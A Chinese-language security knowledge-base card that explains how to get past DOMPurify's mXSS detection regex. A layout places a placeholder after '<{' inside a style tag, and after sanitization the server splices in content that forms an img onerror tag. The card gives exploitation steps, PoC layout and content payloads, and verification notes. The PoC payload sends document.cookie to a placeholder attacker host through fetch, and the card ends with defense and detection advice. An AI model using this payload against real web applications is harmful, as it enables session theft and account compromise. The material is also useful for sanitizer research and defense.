---
id: web-generic-xss-dompurify-mxss-lt-brace-style-placeholder-splice
title: DOMPurify mXSS 检测正则 /<[/\w]/ 漏掉 `<{`：style 原始文本保留 `<`，服务端占位符替换后拼出 img 事件标签
type: scenario
domain: web
path: web/generic/xss
technique: dompurify-mxss-regex-lt-brace-style-placeholder-splice
tags:
- web
- xss
- dompurify
- mxss
- sanitizer-bypass
- style
- placeholder
- template
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1054
  verified_at: '2026-12-10T21:48:11+08:00'
  notes: 已对照 Safe layout revenge 原文与图17-20核对；本地复跑 DOMPurify 3.2.4 加 jsdom 复现：布局净化前后一致，拼接后解析出 img src=1 onerror 元素；源码确认 _sanitizeElements 的 mXSS 检测正则为 /<[/\w]/ 且需 innerHTML 与 textContent 同时命中，<{ 不匹配；对照 div/textarea 转义、直接 img 被整节点移除均成立；--force append 理由成立（与属性注入卡、MathML 卡机制不同）。未验证点：未在真实浏览器跑 bot 外带。
url: /docs/web/generic/xss/web-generic-xss-dompurify-mxss-lt-brace-style-placeholder-splice/
draft: false
kb_aliases:
- <{ 绕过 DOMPurify mXSS 检测
- DOMPurify mXSS 正则绕过
- style 原始文本占位符拼接 XSS
- layout content 拼成标签
- ALLOW_DATA_ATTR false 后的 XSS 绕过
- 占位符标签位置拼接
---

## 一句话结论

当应用把 layout 与 content 分别用 DOMPurify 净化、再用 `{{content}}` 占位符字符串替换拼接成最终 HTML 时，布局写成 `xxx<style>{{content}}<{{content}}</style>`：其中 `<{` 不匹配 DOMPurify mXSS 检测正则 `/<[/\w]/`，style 原始文本被原样保留（`<` 在序列化时不转义）；content 提供 `img src=1 onerror=... <style></style>`，拼接后 content 内的 `</style>` 提前闭合原始文本，布局遗留的 `<` 与 content 的 `img ...` 组成真实 `<img>` 开始标签，`onerror` 执行——即使 `ALLOW_DATA_ATTR`/`ALLOW_ARIA_ATTR` 等属性通道已全部关闭。

## 原理

- **DOMPurify 的 mXSS 启发式检测**：`_sanitizeElements` 对「有子节点但没有元素子节点」的节点做检查——若其 `innerHTML` 与 `textContent` 同时匹配 `/<[/\w]/g`（`<` 后跟 `/` 或单词字符），即判定为命名空间混淆型 mXSS 并把整个节点移除。style 元素的文本是 `{{content}}<{{content}}`，`<` 后紧跟 `{`，不匹配该正则，于是 style 被保留。
- **对照验证**：若布局直接写 `<style>{{content}}<img src=x onerror=... </style>`，style 的 textContent 含 `<i`，两个正则均命中，整个 style 节点被移除（本地以 DOMPurify 3.2.4 + jsdom 实测：净化结果只剩 `xxx`）。因此占位符前的 `<` 必须紧邻一个非 `/`、非单词字符的字符（本例为 `{`）。
- **raw text 序列化不转义 `<`**：HTML 序列化算法对 style/script 等 raw text 元素的内容按原样输出，DOMPurify 返回的净化后布局字符串中 `<{{content}}` 中的 `<` 保持字面量；若换成 `<div>` 或 `<textarea>` 承载占位符，序列化会把 `<` 转义为 `&lt;`，拼接后无法形成标签（同样本地实测）。
- **拼接后的浏览器解析**：服务端 `layout.replace(/\{\{content\}\}/g, sanitizedContent)` 把 content 填入两处占位符。第一处 content 进入 style 原始文本，其中 content 自带的 `<style></style>` 的 `</style>` 提前结束外层 style；随后布局遗留的 `<` 与第二份 content 的 `img src=1 onerror=...` 拼成 `<img ...>` 开始标签（content 里的 `<style>` 在标签内部被解析为属性名，末尾布局的 `</style>` 成为游离结束标签），`src=1` 加载失败触发 `onerror`。
- **与属性逃逸的区别**：危险标签在净化阶段并不存在——DOMPurify 看到的只是 style 文本和纯文本 content；标签是「拼接后在浏览器解析阶段」才形成。注入位置是标签起始（tag-start）而非属性值，因此不依赖 `data-*`/`aria-*` 或任何属性白名单。
- **长度**：布局 41 字符、content 约 80 字符，两份 content 拼接后仍远低于常见的 500 字符限制。

## 触发条件

- 布局与内容分别净化后再字符串拼接，占位符落在标签位置（标签名/属性名之间）而非属性值内；
- 布局含 style（或 script 等 raw text 元素），且占位符前有字面量 `<`，`<` 后紧跟的字符在净化时使 `/<[/\w]/` 不匹配（如 `<{`）；
- content 能提供标签其余部分（`img ...` 或 `svg ...`）并自带一个能提前闭合外层 raw text 的 `</style>`（通常即 `<style></style>`）；
- 攻击者可分别控制布局与内容（如匿名 session 的 layout/post 接口）。

## 利用步骤

1. 观察净化流程：layout 与 content 各自 `DOMPurify.sanitize`，post 阶段执行 `layout.replace(/\{\{content\}\}/g, sanitizedContent)`。
2. `POST /api/layout`：`xxx<style>{{content}}<{{content}}</style>`（`<` 后必须紧跟 `{`）。
3. `POST /api/post`：`img src=1 onerror=fetch('http://attacker:8080/?c='+document.cookie) <style></style>`（`img` 前不带 `<`，开头的 `<` 由布局遗留；末尾 `<style></style>` 用于闭合外层 style）。
4. 访问生成的 `/post/<id>`：浏览器解析出 `<img onerror>`，事件触发并把 Cookie（或 bot 页面数据）外带。

## PoC

```text
# layout（第一处占位符在 style 原始文本内，第二处紧跟在字面量 < 之后）
xxx<style>{{content}}<{{content}}</style>

# content（标签体 + 用于提前闭合外层 style 的空 style 元素）
img src=1 onerror=fetch('http://attacker:8080/?c='+document.cookie) <style></style>
```

```text
# 拼接后的最终 HTML（两份 content 各出现一次）
xxx<style>img src=1 onerror=... <style></style><img src=1 onerror=... <style></style></style>
# 浏览器实际解析出：<img src="1" onerror="fetch(...)" <style="">
```

```text
# 本地验证（DOMPurify 3.2.4 + jsdom）
# - 布局净化前后完全一致（< 未被转义、style 未被移除）
# - 拼接后 DOM 中存在带 onerror 的 img 元素
# - 对照组：<style>{{content}}<img ...</style> 被整节点移除；<div>/<textarea> 版本 < 被转义
```

## 变体与关联

- 同应用模式的属性值位置逃逸（不依赖本卡机制）：见 [[web-generic-xss-dompurify-placeholder-splice-attribute-injection]]。
- 同题的 MathML/命名空间混淆解法（解析树在二次解析时变化，而非标签拼接）：见 [[web-generic-xss-dompurify-mathml-style-parser-confusion-mxss]]。
- 变体：`<script>` 原始文本同理保留 `<`；占位符可放在 `</`、属性名等位置，由 content 补齐余下字符；若长度受限可调整填充字符。
- 边界：`<div>`/`<textarea>` 占位符会被转义为 `&lt;`；布局中 `<` 后紧跟字母或 `/` 会被 mXSS 检测整节点移除；应用若在净化前完成占位符替换（先拼接再整体净化）则失效。

## 检测与防御

- 防御：先拼接完整 HTML 再整体净化，或改用结构化渲染（文本节点/属性由框架转义），禁止「净化后再字符串替换」的流程；升级 DOMPurify 并保持 mXSS 检测开启；部署 CSP 禁止内联事件处理器。
- 检测：布局接口出现 `<style>{{content}}<{{content}}` 这类占位符紧邻 `<{` 的模板；内容接口出现不带 `<` 的标签体片段（`img src=... onerror=...`）；post 页面加载后产生外联请求。
